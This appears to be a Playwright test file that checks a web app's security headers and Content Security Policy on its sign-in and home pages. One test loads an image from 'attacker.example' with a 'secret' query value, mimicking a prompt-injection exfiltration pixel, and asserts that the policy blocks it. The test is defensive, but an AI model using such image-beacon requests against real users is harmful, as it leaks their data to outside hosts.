import { expect, test } from "./fixtures";

// Each page also runs under the fixture's check: no CSP violation while it loads, hydrates
// and streams its boundaries in.
for (const path of ["/sign-in", "/"]) {
  test(`${path} is served with the security headers`, async ({ request }) => {
    // Not followed: `/` signed out is a redirect, and it carries the headers too.
    const response = await request.get(path, { maxRedirects: 0 });
    const headers = response.headers();
    const policy = headers["content-security-policy"] ?? "";
    expect(policy).toContain("default-src 'self'");
    expect(policy).toContain("img-src 'self' data: blob:");
    expect(policy).toContain("connect-src 'self'");
    expect(policy).toContain("frame-ancestors 'none'");
    expect(policy).toContain("object-src 'none'");
    // A production server: React needs eval only in development.
    expect(policy).not.toContain("unsafe-eval");
    expect(headers["referrer-policy"]).toBe("strict-origin-when-cross-origin");
    expect(headers["x-content-type-options"]).toBe("nosniff");
    expect(headers["permissions-policy"]).toBe(
      "camera=(), microphone=(), geolocation=()",
    );
    expect(headers["cross-origin-opener-policy"]).toBe("same-origin");
    // Nothing that names the framework (security review M7, OUTPUT-6).
    expect(headers["x-powered-by"]).toBeUndefined();
  });
}

test("the policy blocks an external image", async ({ page, cspViolations }) => {
  await page.goto("/sign-in");
  // What a Markdown image from a prompt injection would be, had it reached the DOM: the
  // policy is the second line behind the renderer.
  const blocked = await page.evaluate(
    () =>
      new Promise<boolean>((resolve) => {
        const image = new Image();
        image.addEventListener("load", () => resolve(false));
        image.addEventListener("error", () => resolve(true));
        image.src = "https://attacker.example/pixel.png?d=secret";
      }),
  );
  expect(blocked).toBe(true);
  await expect.poll(() => cspViolations.join("\n")).toContain("img-src");
  // Expected here, while the fixture checks for none: closed first, so no late report
  // (the console's copy of it) comes in after the list is cleared.
  await page.close();
  cspViolations.length = 0;
});

test("the theme script and a toast run under the policy", async ({ page }) => {
  await page.emulateMedia({ colorScheme: "dark" });
  // A failed GitHub sign-in shows a Sonner toast (its stylesheet is inserted at run time).
  await page.goto("/sign-in?error=access_denied&error_description=denied");
  await expect(page.getByText("GitHub sign-in was cancelled")).toBeVisible();
  // next-themes' inline script set the system theme before hydration.
  await expect(page.locator("html")).toHaveClass(/\bdark\b/);
  await expect(page.getByRole("button", { name: "Try as guest" })).toBeEnabled();
});
